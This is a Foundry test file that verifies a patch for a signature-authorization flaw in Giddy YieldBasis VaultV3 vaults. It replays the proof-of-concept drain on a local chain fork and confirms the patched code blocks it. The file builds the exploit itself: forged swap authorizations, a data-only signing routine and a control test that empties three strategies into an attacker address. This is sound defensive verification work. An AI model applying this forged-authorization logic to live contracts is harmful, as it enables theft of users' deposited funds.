// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";
import {
    AttackHelper,
    SwapInfo,
    VaultAuth,
    IGiddyVaultV3,
    ATTACKER,
    VAULT_TBTC,
    VAULT_CBBTC,
    VAULT_WBTC,
    STRATEGY_TBTC,
    STRATEGY_CBBTC,
    STRATEGY_WBTC,
    YB_TBTC_GAUGE,
    YB_CBBTC_GAUGE,
    YB_WBTC_GAUGE,
    TEST_SIGNER_KEY,
    VAULTAUTH_TYPEHASH
} from "./giddyvaultv3_compound_auth_exp.sol";

// Patch verification for the Giddy YieldBasis VaultV3 compound-authorization drain (Apr 2026).
//
// The fix (patch/fix.diff): GiddyVaultV3._validateAuthorization() signs every SwapInfo field
// (fromToken, toToken, amount, aggregator, keccak256(data)) under a SwapInfo typehash, and commits
// vaultSwaps and compoundSwaps as two separate arrays. The original signed only keccak256(data).
// patch/runtime/<address>.hex is the patched source compiled with the on-chain implementation's
// exact settings by crypto-training's scripts/build-poc-patch.mjs: the same bytes the EVM
// Playground runs in "Patched" mode. It is etched over the shared vault implementation that all
// three vault beacon proxies delegate to.
//
// The attack is the PoC's own AttackHelper, imported from test/giddyvaultv3_compound_auth_exp.sol,
// with the same forged swaps and the same (data-only) signing formula.
//
// Run offline: _shared/run_poc.sh 2026-04-giddyvaultv3_compound_auth_exp -vv

interface IGiddyVaultV3Full {
    function nonceUsed(bytes32 nonce) external view returns (bool);
    function compound(VaultAuth calldata auth) external;
}

interface IStrategyFactoryLike {
    function owner() external view returns (address);
    function setAuthorizedSigner(address authorizedSigner, bool authorized) external;
    function isAuthorizedSigner(address signer) external view returns (bool);
}

interface IStrategyLike {
    function factory() external view returns (address);
}

contract GiddyVaultV3PatchTest is Test {
    address constant VAULT_IMPL = 0x5F0Ad32C00641D1d2Bb628fF341e0D4bb4494318;
    string constant PATCHED_RUNTIME = "patch/runtime/0x5f0ad32c00641d1d2bb628ff341e0d4bb4494318.hex";

    // EIP-712 types of the patched vault.
    bytes32 constant PATCHED_VAULTAUTH_TYPEHASH = keccak256(
        "VaultAuth(bytes32 nonce,uint256 deadline,uint256 amount,SwapInfo[] vaultSwaps,SwapInfo[] compoundSwaps)SwapInfo(address fromToken,address toToken,uint256 amount,address aggregator,bytes data)"
    );
    bytes32 constant SWAPINFO_TYPEHASH =
        keccak256("SwapInfo(address fromToken,address toToken,uint256 amount,address aggregator,bytes data)");

    // The fork state already has code at this test's first CREATE address (CreateCollision),
    // so the helper is deployed with CREATE2.
    bytes32 constant HELPER_SALT = keccak256("giddy-patch-test");

    error InvalidAuthorization(string reason);
    error NonceAlreadyUsed(bytes32 nonce);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 24_942_491);
        // Same as the PoC: register a throwaway keeper key with the shared strategy factory.
        address factory = IStrategyLike(STRATEGY_TBTC).factory();
        address signer = vm.addr(TEST_SIGNER_KEY);
        if (!IStrategyFactoryLike(factory).isAuthorizedSigner(signer)) {
            vm.prank(IStrategyFactoryLike(factory).owner());
            IStrategyFactoryLike(factory).setAuthorizedSigner(signer, true);
        }
        vm.label(VAULT_IMPL, "GiddyVaultV3 impl");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---------------------------------------------------------------- PoC attack (unchanged)

    function _drainSwap(address gaugeToken, address helper) internal pure returns (SwapInfo memory) {
        return SwapInfo({
            fromToken: gaugeToken,
            toToken: helper,
            amount: type(uint256).max,
            aggregator: helper,
            data: abi.encodeCall(AttackHelper.fakeSwap, ())
        });
    }

    function _forgedAuth(address vault, address gauge, address helper, uint256 nSwaps, string memory tag)
        internal
        returns (VaultAuth memory auth)
    {
        auth.nonce = keccak256(bytes(tag));
        auth.deadline = block.timestamp + 1 days;
        auth.vaultSwaps = new SwapInfo[](0);
        auth.compoundSwaps = new SwapInfo[](nSwaps);
        for (uint256 i = 0; i < nSwaps; ++i) {
            auth.compoundSwaps[i] = _drainSwap(gauge, helper);
        }
        auth.signature = _signDataOnly(vault, auth);
    }

    /// The vulnerable vault's digest (the PoC's signAuth): only keccak256(swap.data) is signed.
    function _signDataOnly(address vault, VaultAuth memory auth) internal returns (bytes memory) {
        bytes memory dataArray;
        for (uint256 i = 0; i < auth.vaultSwaps.length; ++i) {
            dataArray = abi.encodePacked(dataArray, keccak256(auth.vaultSwaps[i].data));
        }
        for (uint256 i = 0; i < auth.compoundSwaps.length; ++i) {
            dataArray = abi.encodePacked(dataArray, keccak256(auth.compoundSwaps[i].data));
        }
        bytes32 structHash = keccak256(
            abi.encodePacked(
                VAULTAUTH_TYPEHASH, abi.encode(auth.nonce, auth.deadline, auth.amount, keccak256(dataArray))
            )
        );
        return _sign(vault, structHash);
    }

    /// The patched vault's digest: every SwapInfo field, two separate arrays.
    function _signFull(address vault, VaultAuth memory auth) internal returns (bytes memory) {
        bytes memory vaultSwapHashes;
        bytes memory compoundSwapHashes;
        for (uint256 i = 0; i < auth.vaultSwaps.length; ++i) {
            vaultSwapHashes = abi.encodePacked(vaultSwapHashes, _hashSwap(auth.vaultSwaps[i]));
        }
        for (uint256 i = 0; i < auth.compoundSwaps.length; ++i) {
            compoundSwapHashes = abi.encodePacked(compoundSwapHashes, _hashSwap(auth.compoundSwaps[i]));
        }
        bytes32 structHash = keccak256(
            abi.encodePacked(
                PATCHED_VAULTAUTH_TYPEHASH,
                abi.encode(
                    auth.nonce, auth.deadline, auth.amount, keccak256(vaultSwapHashes), keccak256(compoundSwapHashes)
                )
            )
        );
        return _sign(vault, structHash);
    }

    function _hashSwap(SwapInfo memory s) internal pure returns (bytes32) {
        return keccak256(abi.encode(SWAPINFO_TYPEHASH, s.fromToken, s.toToken, s.amount, s.aggregator, keccak256(s.data)));
    }

    function _sign(address vault, bytes32 structHash) internal returns (bytes memory) {
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", IGiddyVaultV3(vault).DOMAIN_SEPARATOR(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(TEST_SIGNER_KEY, digest);
        return abi.encodePacked(r, s, v);
    }

    function _one(address a) internal pure returns (address[] memory arr) {
        arr = new address[](1);
        arr[0] = a;
    }

    function _two(address a) internal pure returns (address[] memory arr) {
        arr = new address[](2);
        arr[0] = a;
        arr[1] = a;
    }

    // ---------------------------------------------------------------- tests

    /// Control: on the original implementation the PoC drains all three strategies.
    function test_vulnerable_exploitDrainsStrategies() public {
        vm.startPrank(ATTACKER);
        AttackHelper helper = new AttackHelper{salt: HELPER_SALT}();
        address h = address(helper);
        helper.run(VAULT_TBTC, STRATEGY_TBTC, YB_TBTC_GAUGE, _forgedAuth(VAULT_TBTC, YB_TBTC_GAUGE, h, 1, "t"), _one(YB_TBTC_GAUGE));
        helper.run(VAULT_CBBTC, STRATEGY_CBBTC, YB_CBBTC_GAUGE, _forgedAuth(VAULT_CBBTC, YB_CBBTC_GAUGE, h, 2, "c"), _two(YB_CBBTC_GAUGE));
        helper.run(VAULT_WBTC, STRATEGY_WBTC, YB_WBTC_GAUGE, _forgedAuth(VAULT_WBTC, YB_WBTC_GAUGE, h, 2, "w"), _two(YB_WBTC_GAUGE));
        vm.stopPrank();

        emit log_named_decimal_uint("vulnerable: attacker g(yb-tBTC)", IERC20(YB_TBTC_GAUGE).balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("vulnerable: attacker g(yb-cbBTC)", IERC20(YB_CBBTC_GAUGE).balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("vulnerable: attacker g(yb-WBTC)", IERC20(YB_WBTC_GAUGE).balanceOf(ATTACKER), 18);
        assertGt(IERC20(YB_TBTC_GAUGE).balanceOf(ATTACKER), 3 ether);
        assertGt(IERC20(YB_CBBTC_GAUGE).balanceOf(ATTACKER), 6 ether);
        assertGt(IERC20(YB_WBTC_GAUGE).balanceOf(ATTACKER), 6 ether);
        assertEq(IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC), 0, "tBTC strategy emptied");
    }

    /// The same attack against the patched implementation: every compound() reverts at the
    /// signature check, nothing is approved, the strategies keep their gauge tokens.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 tbtcBefore = IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC);
        uint256 cbBefore = IERC20(YB_CBBTC_GAUGE).balanceOf(STRATEGY_CBBTC);
        uint256 wBefore = IERC20(YB_WBTC_GAUGE).balanceOf(STRATEGY_WBTC);

        vm.startPrank(ATTACKER);
        AttackHelper helper = new AttackHelper{salt: HELPER_SALT}();
        address h = address(helper);
        VaultAuth memory a1 = _forgedAuth(VAULT_TBTC, YB_TBTC_GAUGE, h, 1, "t");
        VaultAuth memory a2 = _forgedAuth(VAULT_CBBTC, YB_CBBTC_GAUGE, h, 2, "c");
        VaultAuth memory a3 = _forgedAuth(VAULT_WBTC, YB_WBTC_GAUGE, h, 2, "w");
        vm.expectRevert(abi.encodeWithSelector(InvalidAuthorization.selector, "Invalid signature"));
        helper.run(VAULT_TBTC, STRATEGY_TBTC, YB_TBTC_GAUGE, a1, _one(YB_TBTC_GAUGE));
        vm.expectRevert(abi.encodeWithSelector(InvalidAuthorization.selector, "Invalid signature"));
        helper.run(VAULT_CBBTC, STRATEGY_CBBTC, YB_CBBTC_GAUGE, a2, _two(YB_CBBTC_GAUGE));
        vm.expectRevert(abi.encodeWithSelector(InvalidAuthorization.selector, "Invalid signature"));
        helper.run(VAULT_WBTC, STRATEGY_WBTC, YB_WBTC_GAUGE, a3, _two(YB_WBTC_GAUGE));
        vm.stopPrank();

        emit log_named_decimal_uint("patched: tBTC strategy g(yb-tBTC)", IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC), 18);
        emit log_named_decimal_uint("patched: cbBTC strategy g(yb-cbBTC)", IERC20(YB_CBBTC_GAUGE).balanceOf(STRATEGY_CBBTC), 18);
        emit log_named_decimal_uint("patched: WBTC strategy g(yb-WBTC)", IERC20(YB_WBTC_GAUGE).balanceOf(STRATEGY_WBTC), 18);
        assertEq(IERC20(YB_TBTC_GAUGE).balanceOf(ATTACKER), 0, "attacker got no g(yb-tBTC)");
        assertEq(IERC20(YB_CBBTC_GAUGE).balanceOf(ATTACKER), 0, "attacker got no g(yb-cbBTC)");
        assertEq(IERC20(YB_WBTC_GAUGE).balanceOf(ATTACKER), 0, "attacker got no g(yb-WBTC)");
        assertEq(IERC20(YB_TBTC_GAUGE).allowance(STRATEGY_TBTC, h), 0, "no approval to the helper");
        assertEq(IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC), tbtcBefore, "tBTC strategy keeps its balance");
        assertEq(IERC20(YB_CBBTC_GAUGE).balanceOf(STRATEGY_CBBTC), cbBefore, "cbBTC strategy keeps its balance");
        assertEq(IERC20(YB_WBTC_GAUGE).balanceOf(STRATEGY_WBTC), wBefore, "WBTC strategy keeps its balance");
    }

    /// The incident's mechanism with the patched signing scheme: the keeper signs a full compound
    /// plan (its own token, router and amount). Reusing that signature with the attacker's
    /// fromToken / aggregator / amount fails, because those fields are now in the digest.
    function test_patched_keeperSignatureCannotBeRetargeted() public {
        _applyPatch();
        address router = makeAddr("keeper's router");
        address rewardToken = makeAddr("reward token");
        VaultAuth memory auth;
        auth.nonce = keccak256("keeper plan");
        auth.deadline = block.timestamp + 1 days;
        auth.vaultSwaps = new SwapInfo[](0);
        auth.compoundSwaps = new SwapInfo[](1);
        auth.compoundSwaps[0] = SwapInfo({
            fromToken: rewardToken,
            toToken: rewardToken,
            amount: 1e18,
            aggregator: router,
            data: abi.encodeCall(AttackHelper.fakeSwap, ())
        });
        auth.signature = _signFull(VAULT_TBTC, auth); // valid for the keeper's plan

        vm.startPrank(ATTACKER);
        AttackHelper helper = new AttackHelper{salt: HELPER_SALT}();
        // Same signature and same calldata, attacker's token, spender and amount.
        auth.compoundSwaps[0] = _drainSwap(YB_TBTC_GAUGE, address(helper));
        vm.expectRevert(abi.encodeWithSelector(InvalidAuthorization.selector, "Invalid signature"));
        helper.run(VAULT_TBTC, STRATEGY_TBTC, YB_TBTC_GAUGE, auth, _one(YB_TBTC_GAUGE));
        vm.stopPrank();
        assertEq(IERC20(YB_TBTC_GAUGE).balanceOf(ATTACKER), 0);
        assertFalse(IGiddyVaultV3Full(VAULT_TBTC).nonceUsed(auth.nonce), "nonce not consumed");
    }

    /// Functionality: a compound() signed over the full plan still passes validation and runs
    /// (rewards claimed, swap list processed, yield recorded); its nonce is consumed and a replay
    /// is rejected.
    function test_patched_fullySignedCompoundStillWorks() public {
        _applyPatch();
        VaultAuth memory auth;
        auth.nonce = keccak256("honest compound");
        auth.deadline = block.timestamp + 1 days;
        auth.vaultSwaps = new SwapInfo[](0);
        auth.compoundSwaps = new SwapInfo[](1);
        // A planned swap with nothing to sell this time (amount 0 is skipped by swapRewardTokens).
        auth.compoundSwaps[0] = SwapInfo({
            fromToken: YB_TBTC_GAUGE,
            toToken: YB_TBTC_GAUGE,
            amount: 0,
            aggregator: address(0),
            data: ""
        });
        auth.signature = _signFull(VAULT_TBTC, auth);

        uint256 strategyBefore = IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC);
        address anyone = makeAddr("anyone");
        vm.prank(anyone);
        IGiddyVaultV3Full(VAULT_TBTC).compound(auth);
        assertTrue(IGiddyVaultV3Full(VAULT_TBTC).nonceUsed(auth.nonce), "nonce consumed");
        assertGe(IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC), strategyBefore, "strategy balance not reduced");
        emit log_named_decimal_uint("patched: tBTC strategy g(yb-tBTC) after compound", IERC20(YB_TBTC_GAUGE).balanceOf(STRATEGY_TBTC), 18);

        vm.expectRevert(abi.encodeWithSelector(NonceAlreadyUsed.selector, auth.nonce));
        IGiddyVaultV3Full(VAULT_TBTC).compound(auth);
    }
}
